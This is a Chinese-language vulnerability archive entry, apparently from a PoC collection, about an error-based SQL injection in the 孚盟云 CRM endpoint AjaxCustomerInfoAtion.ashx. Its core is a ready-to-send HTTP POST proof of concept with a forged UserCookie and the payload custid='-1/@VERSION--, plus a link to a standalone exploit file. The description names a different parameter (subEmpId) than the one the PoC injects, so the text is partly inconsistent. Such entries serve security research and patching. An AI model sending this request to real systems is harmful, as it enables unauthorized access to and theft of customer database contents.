---
title: 孚盟云 CRM /m/Dingding/Ajax/AjaxCustomerInfoAtion.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Fumeng
biupoc_url: https://poc.biu.life/ti/CokaDtzd4hhZh8XKQ0RIh8GEDdmwCz4wm76g4NQMM2RuaYBF9ATBRlwUbmBgxOiOWlvFWKWK9oX_llXuwdZmw_6QdYFneDW1E8h1QVhZDlKhs72gqiTRI7aHLL_uIiQ
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxCustomerInfoAtion-sqli.html
- https://www.ddpoc.com/DVB-2025-10543.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxCustomizeReport-sqli.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4322333.html
---

# 孚盟云 CRM /m/Dingding/Ajax/AjaxCustomerInfoAtion.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CokaDtzd4hhZh8XKQ0RIh8GEDdmwCz4wm76g4NQMM2RuaYBF9ATBRlwUbmBgxOiOWlvFWKWK9oX_llXuwdZmw_6QdYFneDW1E8h1QVhZDlKhs72gqiTRI7aHLL_uIiQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

孚盟云CRM系统的/m/Dingding/Ajax/AjaxCustomerInfoAtion.ashx接口在处理subEmpId参数时，未对用户输入的SQL语句进行有效过滤和校验，存在报错型SQL注入漏洞。攻击者可通过构造恶意的SQL注入语句，利用该漏洞非法获取数据库敏感信息，甚至执行任意SQL命令。

## PoC

```http
POST /m/Dingding/Ajax/AjaxCustomerInfoAtion.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 37
Cookie: UserCookie={"empId":"1"}

method=getTitle&custid='-1/@VERSION--
```

独立文件：[`pocs/2026/2026_孚盟云-crm-m-dingding-ajax-ajaxcustomerinfoation-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云-crm-m-dingding-ajax-ajaxcustomerinfoation-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fumeng
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxCustomerInfoAtion-sqli.html
- https://www.ddpoc.com/DVB-2025-10543.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxCustomizeReport-sqli.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4322333.html
